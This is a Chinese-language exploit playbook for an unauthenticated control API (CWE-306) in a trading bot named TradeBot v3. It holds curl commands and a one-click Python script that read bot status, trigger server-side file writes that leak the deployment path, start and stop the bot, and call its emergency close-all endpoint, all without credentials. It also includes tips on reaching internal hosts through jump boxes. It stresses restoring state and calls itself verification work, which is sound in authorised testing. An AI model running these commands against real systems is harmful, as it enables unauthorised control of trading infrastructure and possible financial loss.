# TradeBot v3 控制面未授权（broken access control / CWE-306）

## 1. 前置条件与指纹
- 目标形如 `http://<host>:8080`，**明文 HTTP**，所有响应为 `application/json`，无 SPA 外壳。
- 路由是扁平的 `/api/<action>` 风格，**没有** `/api/v1` 前缀。
- 服务自述 TradeBot v3，实测部署路径固定为 `/home/ubuntu/trade-bot-v3/`（回显在 fetch_candles 响应里）。
- 攻击者只需网络可达（内网直连 / SNAT / 跳板）。**不需要 Cookie、Authorization、Token、签名、CSRF token，任何东西。**

先做指纹：
```bash
T=http://<host>:8080
curl -s -i $T/api/bot/status
# 期望: HTTP/1.1 200 + Content-Type: application/json
# 200 却返回 <!DOCTYPE html> = 打到了别的 Web 服务，不是 TradeBot
```

## 2. 验证顺序（先读 → 轻量写 → 启停 → 复核 → 恢复）

### 2.1 读基线
```bash
curl -s $T/api/bot/status
```
命中特征字段：
```json
{"running":false,"pid":null,"mode":"paper","account_equity":50.0,
 "max_slots":3,"leverage":2.5,"target_coins":["<14 个币种>"],
 "open_positions":[],"trades_count":608,"win_rate":35.0}
```
看到 `mode/account_equity/target_coins/trades_count/win_rate` 这类真实业务字段，才能确认是活的控制面，不是 mock。

### 2.2 无凭据触发服务端取数并落盘（回显绝对路径）
```bash
curl -s -X POST $T/api/fetch_candles \
  -H 'Content-Type: application/json' \
  -d '{"coin":"BTC","timeframe":"1h","days":1}'
```
期望：
```json
{"success":true,"coin":"BTC","count":1000,
 "start":"2026-09-25 07:00","end":"2026-11-05 22:00",
 "file":"/home/ubuntu/trade-bot-v3/data/BTC_candles.json"}
```
这一步同时证明三件事：无鉴权、服务端会执行取数/写文件、泄露部署绝对路径与运行用户主目录。**注意它会写盘并消耗外部行情额度，别刷。**

### 2.3 拉起机器人（写路由，空体即可）
```bash
curl -s -X POST $T/api/bot/start -H 'Content-Type: application/json'
```
期望：
```json
{"success":true,"message":"Bot started successfully in PAPER mode.","pid":1664805,"mode":"paper"}
```

### 2.4 复核是否真的启动（关键：防"空壳响应"误报）
```bash
curl -s $T/api/bot/status
```
必须看到 `"running":true,"pid":<上一步的 pid>,"uptime_seconds":N`。若仍然 `running:false`，不算成功（可能只回 message 不干活，或进程起来后立刻崩）。

### 2.5 立刻恢复原状
```bash
curl -s -X POST $T/api/bot/stop -H 'Content-Type: application/json'
curl -s $T/api/bot/status
```
期望 stop 返回 `{"success":true,"message":"Bot (PID <pid>) stopped successfully."}`，status 回到 `{"running":false,"pid":null}`。**这一步必须做，且要复核，做到零残留。**

### 2.6 紧急清仓路由的鉴权边界（仅当 0 仓位时）
```bash
curl -s -X POST $T/api/bot/close_all -H 'Content-Type: application/json'
```
期望 `{"success":true,"message":"Emergency closed 0 open positions.","closed_count":0,"symbols":[]}`。
先看 `open_positions` 长度：**非空时绝对不要调这个接口**，那会造成真实平仓/资金影响。本步只在 0 仓位下用于判定鉴权边界。

## 3. 一键脚本（urllib，零依赖，带自恢复）
```python
import json, time, urllib.request

T = "http://10.3.17.129:8080"          # 换成目标

def req(method, path, body=None):
    data = json.dumps(body).encode() if body is not None else b""
    r = urllib.request.Request(T + path, data=data, method=method,
                               headers={"Content-Type": "application/json",
                                        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0"})
    with urllib.request.urlopen(r, timeout=15) as f:
        return f.status, json.loads(f.read().decode())

st, before = req("GET", "/api/bot/status")
print("status", st, before)
assert st == 200 and "running" in before, "不是 TradeBot 控制面"

st, r = req("POST", "/api/bot/start")            # 空体
print("start", st, r)
time.sleep(2)
st, mid = req("GET", "/api/bot/status")
assert mid.get("running") is True, "start 未真实生效，结论不成立"
print("running pid=", mid.get("pid"))

st, r = req("POST", "/api/bot/stop")             # 立刻恢复
print("stop", st, r)
time.sleep(1)
st, after = req("GET", "/api/bot/status")
assert after.get("running") is False and after.get("pid") is None, "未恢复到原状，人工介入"
print("restored", after)
```
把每发间隔控制在 ≥1.5s，不重试，避免对交易系统造成压力。

## 4. 判定与证伪
成立：以上所有请求在**完全没有 Cookie/Token** 的情况下返回 200 + 结构化 JSON；`start` 返回 pid 且 `status.running` 真实由 false 翻为 true；`stop` 后能复核回 false。
不成立（任何一种即证伪）：
- 任一控制路由返回 401/403；
- start 返回 200 但 status 始终 `running:false`；
- 所有路径 404（路径/版本不符）；或返回 HTML 而非 JSON。

## 5. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 401 / 403 | 该实例装了鉴权（可能已修补），结论不成立，别硬拗 |
| 404 | 版本不是 v3 或控制面挂在别的端口/前缀；看首页与前端 JS 提路由 |
| 405 Method Not Allowed | 写路由必须 POST（GET 不生效） |
| 200 + HTML | 打到了同端口的其他 Web 服务/反代默认页，不是 TradeBot |
| 空体 POST 报 400/JSON 解析错 | 尝试 `-d '{}'` 或补 `Content-Length: 0` |
| 连接超时 / refused | 网络不可达：换内网直连、SNAT 出口或跳板 |
| start 成功但 status 不变 | 空壳实现或进程秒退；查 pid 是否存在、看日志，不能记为漏洞成立 |

## 6. 风险控制（复用时必须遵守）
1. 顺序永远是「读 → 轻写 → 启停 → 复核 → 恢复」，每一步都留证据。
2. 只在目标本来 `running:false` 时做启停验证，避免干扰正在运行的实盘策略；若本来在跑，禁止 stop。
3. `close_all` 只在 `open_positions == []` 时调用。
4. 不修改任何参数（杠杆、槽位、币种、模式），不触发下单。
5. `fetch_candles` 一次即可，别反复刷，避免写盘与外部行情额度消耗。
6. 结束必须复核 `running` 与开始时一致（零残留）。